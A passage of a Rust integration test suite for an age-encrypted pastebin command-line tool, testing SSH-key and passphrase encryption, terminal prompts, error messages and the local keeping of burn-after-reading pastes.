    // stops before the request.
    let mut cmd = Command::new("sh");
    cmd.args(["-c", "exec sh \"$0\" \"$@\" <&-", SCRIPT_PATH])
        .args(["-r", "/dev/stdin", &file]);
    user.setup(&mut cmd);
    let o = finish(cmd.spawn().unwrap());
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert!(o.stdout.is_empty(), "{o:?}");
    let err = text(&o.stderr);
    assert!(err.ends_with("scrip: cannot read /dev/stdin\n"), "{err:?}");
    assert_eq!(entries(&user.folder()), ["tokens"]);
    assert_eq!(lines(&user).len(), 8, "a token for each paste");
    no_secret_in(&log, &["AGE-SECRET-KEY-"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn r_encrypts_to_ssh_keys_and_get_tries_the_two_in_home() {
    if skip_for(
        "r_encrypts_to_ssh_keys_and_get_tries_the_two_in_home",
        missing_ssh_keygen(),
    ) {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let log = user.log_command_lines();
    let ssh = user.home().join(".ssh");
    let ed = ssh.join("id_ed25519");
    let ed_pub = ssh_key(&ed, "ed25519");
    // A key of a type that age cannot use, as a saved copy of
    // github.com/<user>.keys can hold, and a comment.
    let ec_pub = ssh_key(&user.dir.path().join("ec"), "ecdsa");
    let keys = user.file(
        "someone.keys",
        format!("# github.com/someone.keys\n{ec_pub}\n{ed_pub}\n").as_bytes(),
    );
    let plain = b"for the holder of the ssh key\n";

    for r in [&ed_pub, &keys] {
        let o = user.run(&["-r", r], plain);
        let url = printed_plain_link(&o);
        // age names the key that it skips.
        let err = text(&o.stderr);
        assert_eq!(err.contains("ecdsa-sha2-nistp256"), r == &keys, "{err:?}");
        let link = local(&url, sv.port);
        let o = user.run(&["get", "-i", ed.to_str().unwrap(), &link], b"");
        read_back(&o, plain, "-i");
        // Without -i, get takes ~/.ssh/id_ed25519 by itself.
        read_back(&user.run(&["get", &link], b""), plain, "~/.ssh/id_ed25519");
        assert_eq!(entries(&user.folder()), ["tokens"]);
    }

    // Armour that was tampered with behind its header. age 1.4 warns about
    // the ssh key before it fails, and the error line is the one that
    // counts.
    let url = printed_plain_link(&user.run(&["-r", &ed_pub], &[b'x'; 8000]));
    let armour = text(&raw(sv.port, &slug_of(&url)).1);
    let mut rows: Vec<String> = armour.lines().map(String::from).collect();
    let mid = rows.len() / 2;
    let swap = if rows[mid].starts_with('A') { "B" } else { "A" };
    rows[mid].replace_range(0..1, swap);
    let url = printed_url(&user.run(&[], (rows.join("\n") + "\n").as_bytes()));
    let err = one_error(&user.run(&["get", &local(&url, sv.port)], b""));
    assert!(
        err.starts_with("scrip: cannot decrypt the paste: age: error: "),
        "{err:?}"
    );

    // ~/.ssh/id_rsa too, next to id_ed25519 and alone.
    let rsa_pub = ssh_key(&ssh.join("id_rsa"), "rsa");
    let url = printed_plain_link(&user.run(&["-r", &rsa_pub], plain));
    let link = local(&url, sv.port);
    read_back(&user.run(&["get", &link], b""), plain, "both keys");
    std::fs::remove_file(&ed).unwrap();
    read_back(
        &user.run(&["get", &link], b""),
        plain,
        "~/.ssh/id_rsa alone",
    );
    assert_eq!(entries(&user.folder()), ["tokens"]);
    no_secret_in(&log, &["PRIVATE KEY", "AGE-SECRET-KEY-"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn p_and_get_ask_for_the_passphrase_on_the_terminal() {
    if skip_for(
        "p_and_get_ask_for_the_passphrase_on_the_terminal",
        missing_script(),
    ) {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let log = user.log_command_lines();
    let pass = passphrase();
    let twice = format!("{pass}\n{pass}\n");
    let once = format!("{pass}\n");
    let words = b"agreed on the phone\n".to_vec();
    let file = user.file("notes", &words);

    // With the paste in a file, and on standard input through a pipe. age
    // asks on the terminal, twice, and the link has no # part.
    let cases: [(&[&str], Option<&[u8]>); 2] = [(&["-p", &file], None), (&["-p"], Some(&words))];
    for (args, input) in cases {
        let (o, shown) = in_terminal(&user, args, input, &twice);
        let url = printed_plain_link(&o);
        assert!(shown.contains("Enter passphrase"), "{args:?}: {shown:?}");
        let (st, armour) = raw(sv.port, &slug_of(&url));
        assert_eq!(st, 200, "{args:?}");
        let armour = text(&armour);
        assert!(armour.starts_with(text(ARMOUR).as_str()), "{armour}");
        assert!(
            armour.lines().nth(1).unwrap().starts_with(SCRYPT),
            "{armour}"
        );
        assert_eq!(entries(&user.folder()), ["tokens"], "{args:?}");

        // get asks once, with the link as argument or on standard input.
        let link = local(&url, sv.port);
        let (o, shown) = in_terminal(&user, &["get", &link], None, &once);
        read_back(&o, &words, "get with the link as argument");
        assert!(shown.contains("Enter passphrase"), "{shown:?}");
        let input = format!("{link}\n");
        let (o, _) = in_terminal(&user, &["get"], Some(input.as_bytes()), &once);
        read_back(&o, &words, "get with the link on standard input");
        assert_eq!(entries(&user.folder()), ["tokens"], "{args:?}");
    }
    no_secret_in(&log, &[&pass, "AGE-SECRET-KEY-"]);
}

#[test]
fn p_and_a_passphrase_paste_need_a_terminal() {
    if skip_for("p_and_a_passphrase_paste_need_a_terminal", missing_setsid()) {
        return;
    }
    let mut user = User::new(0);
    let log = user.log_command_lines();
    let good = [
        "https://t.local/abcd1234".to_string(),
        "https://t.local/raw/abcd1234".to_string(),
        TOKEN.to_string(),
        far().to_string(),
    ];
    let fake = FakeServer::new(200, reply(&good));
    user.url = Some(fake.url());
    let file = user.file("notes", b"secret\n");
    let no_tty = "scrip: age asks for the passphrase on the terminal, and there is none";

    // -p stops before age and before the request, with the paste in a file
    // or on standard input, which is a pipe here.
    let cases: [&[&str]; 3] = [&["-p", &file], &["-p"], &["-b", "-t", "1h", "-p"]];
    for args in cases {
        let o = without_terminal(&user, args, b"secret\n");
        assert_eq!(one_error(&o), no_tty, "{args:?}");
    }
    assert_eq!(fake.hits(), 0, "-p asked the server");
    assert!(!user.folder().exists());

    // get knows a passphrase paste only once it has it, so a burn paste is
    // kept.
    let body = PASSPHRASE_HEADER.as_bytes().to_vec();
    let burn = FakeServer::with_headers(200, "X-Scrip-Burn: 1\r\n", body.clone());
    let o = without_terminal(&user, &["get", &format!("{}/abcd1234", burn.url())], b"");
    let (err, armour) = kept_after(&o, &user, "abcd1234");
    assert_eq!(err, no_tty);
    assert_eq!(armour, body);
    // Without the burn header nothing is kept, here with the link on
    // standard input.
    let plain = FakeServer::with_headers(200, "", body);
    let link = format!("{}/abcd1234\n", plain.url());
    assert_eq!(
        one_error(&without_terminal(&user, &["get"], link.as_bytes())),
        no_tty
    );
    assert_eq!((burn.hits(), plain.hits()), (1, 1));
    assert_eq!(entries(&user.folder()), ["kept"]);
    no_secret_in(&log, &["AGE-SECRET-KEY-"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_wrong_passphrase_prints_nothing_and_a_burn_paste_is_kept() {
    if skip_for(
        "a_wrong_passphrase_prints_nothing_and_a_burn_paste_is_kept",
        missing_script(),
    ) {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let log = user.log_command_lines();
    let pass = passphrase();
    let wrong = format!("not {pass}");
    let typed_wrong = format!("{wrong}\n");
    let twice = format!("{pass}\n{pass}\n");
    let cannot = "scrip: cannot decrypt the paste: age: error: incorrect passphrase";

    let (o, _) = in_terminal(&user, &["-p"], Some(b"not for everyone\n"), &twice);
    let link = local(&printed_plain_link(&o), sv.port);
    let (o, _) = in_terminal(&user, &["get", &link], None, &typed_wrong);
    assert_eq!(one_error(&o), cannot);
    assert_eq!(entries(&user.folder()), ["tokens"]);

    // A burn paste is gone from the server, so its armour is kept, and age
    // reads it with the right passphrase.
    let (o, _) = in_terminal(&user, &["-p", "-b"], Some(b"only once\n"), &twice);
    let url = printed_plain_link(&o);
    let slug = slug_of(&url);
    let (o, _) = in_terminal(&user, &["get", &local(&url, sv.port)], None, &typed_wrong);
    let (err, _) = kept_after(&o, &user, &slug);
    assert_eq!(err, cannot);
    assert_eq!(raw(sv.port, &slug).0, 404, "the server still has it");
    let kept = user.folder().join(format!("kept/{slug}.age"));
    let plain = user.dir.path().join("plain");
    let line = format!(
        "age -d -o {} {}",
        quoted(plain.to_str().unwrap()),
        quoted(kept.to_str().unwrap())
    );
    let (status, _) = terminal(&user, &line, &format!("{pass}\n"));
    assert!(status.success(), "{status:?}");
    assert_eq!(std::fs::read(&plain).unwrap(), b"only once\n");

    // The same without a terminal, where age cannot ask.
    if !skip_for(
        "a_wrong_passphrase_prints_nothing_and_a_burn_paste_is_kept, without a terminal",
        missing_setsid(),
    ) {
        let (o, _) = in_terminal(&user, &["-p", "-b"], Some(b"once more\n"), &twice);
        let url = printed_plain_link(&o);
        let slug = slug_of(&url);
        let o = without_terminal(&user, &["get", &local(&url, sv.port)], b"");
        let (err, _) = kept_after(&o, &user, &slug);
        assert_eq!(
            err,
            "scrip: age asks for the passphrase on the terminal, and there is none"
        );
        let kept = user.folder().join(format!("kept/{slug}.age"));
        let line = format!(
            "age -d -o {} {}",
            quoted(plain.to_str().unwrap()),
            quoted(kept.to_str().unwrap())
        );
        std::fs::remove_file(&plain).unwrap();
        let (status, _) = terminal(&user, &line, &format!("{pass}\n"));
        assert!(status.success(), "{status:?}");
        assert_eq!(std::fs::read(&plain).unwrap(), b"once more\n");
    }
    assert_eq!(entries(&user.folder()), ["kept", "tokens"]);
    no_secret_in(&log, &[&pass, &wrong, "AGE-SECRET-KEY-"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_key_file_that_does_not_fit_prints_nothing_and_a_burn_paste_is_kept() {
    if skip_age("a_key_file_that_does_not_fit_prints_nothing_and_a_burn_paste_is_kept") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let log = user.log_command_lines();
    let keys = user.dir.path().join("keys");
    std::fs::create_dir(&keys).unwrap();
    let (one, one_pub) = age_key_file(&keys, "one");
    let (two, _) = age_key_file(&keys, "two");
    let misfit =
        "scrip: cannot decrypt the paste: age: error: no identity matched any of the recipients";
    let no_key = "scrip: this paste is encrypted, and the link holds no key. \
                  If it was encrypted to your key, name your key file with -i";

    let url = printed_plain_link(&user.run(&["-r", &one_pub], b"for one\n"));
    let link = local(&url, sv.port);
    assert_eq!(
        one_error(&user.run(&["get", "-i", &two, &link], b"")),
        misfit
    );
    // Without -i and with no key in ~/.ssh, the error names -i.
    assert_eq!(one_error(&user.run(&["get", &link], b"")), no_key);
    // A key in ~/.ssh that does not fit is named. age takes a file of its
    // own keys under any name.
    let ssh = user.home().join(".ssh");
    std::fs::create_dir(&ssh).unwrap();
    std::fs::copy(&two, ssh.join("id_ed25519")).unwrap();
    assert_eq!(
        one_error(&user.run(&["get", &link], b"")),
        format!(
            "{misfit}. scrip tried {}, as the link holds no key. Name another key file with -i",
            ssh.join("id_ed25519").display()
        )
    );
    // With -i, or with a key in the link, get tries no key of its own.
    assert_eq!(
        one_error(&user.run(&["get", "-i", &two, &link], b"")),
        misfit
    );
    let (_, other) = printed_link(&user.run(&["-e"], b"another paste\n"));
    let err = one_error(&user.run(&["get", &format!("{link}#{other}")], b""));
    assert!(
        err.starts_with(misfit) && !err.contains("scrip tried"),
        "{err:?}"
    );
    std::fs::remove_file(ssh.join("id_ed25519")).unwrap();
    // Without HOME, get tries no key of its own.
    let mut cmd = user.command(Path::new(SCRIPT_PATH), &["get", &link]);
    cmd.env_remove("HOME");
    assert_eq!(one_error(&finish(cmd.spawn().unwrap())), no_key);
    assert_eq!(entries(&user.folder()), ["tokens"]);

    // A burn paste is gone from the server, so its armour is kept, and age
    // reads it with the right key.
    let cases: [(&[&str], &str); 2] = [(&["-i", &two], misfit), (&[], no_key)];
    for (args, want) in cases {
        let url = printed_plain_link(&user.run(&["-r", &one_pub, "-b"], b"only once\n"));
        let slug = slug_of(&url);
        let link = local(&url, sv.port);
        let mut get = vec!["get"];
        get.extend_from_slice(args);
        get.push(&link);
        let (err, armour) = kept_after(&user.run(&get, b""), &user, &slug);
        assert_eq!(err, want);
        assert_eq!(raw(sv.port, &slug).0, 404, "the server still has it");
        let kept = tempfile::NamedTempFile::new().unwrap();
        std::fs::write(kept.path(), armour).unwrap();
        let o = Command::new("age")
            .args(["-d", "-i", &one])
            .arg(kept.path())
            .output()
            .unwrap();
        assert!(o.status.success(), "{o:?}");
        assert_eq!(o.stdout, b"only once\n");
    }
    assert_eq!(entries(&user.folder()), ["kept", "tokens"]);
    no_secret_in(&log, &["AGE-SECRET-KEY-"]);
}
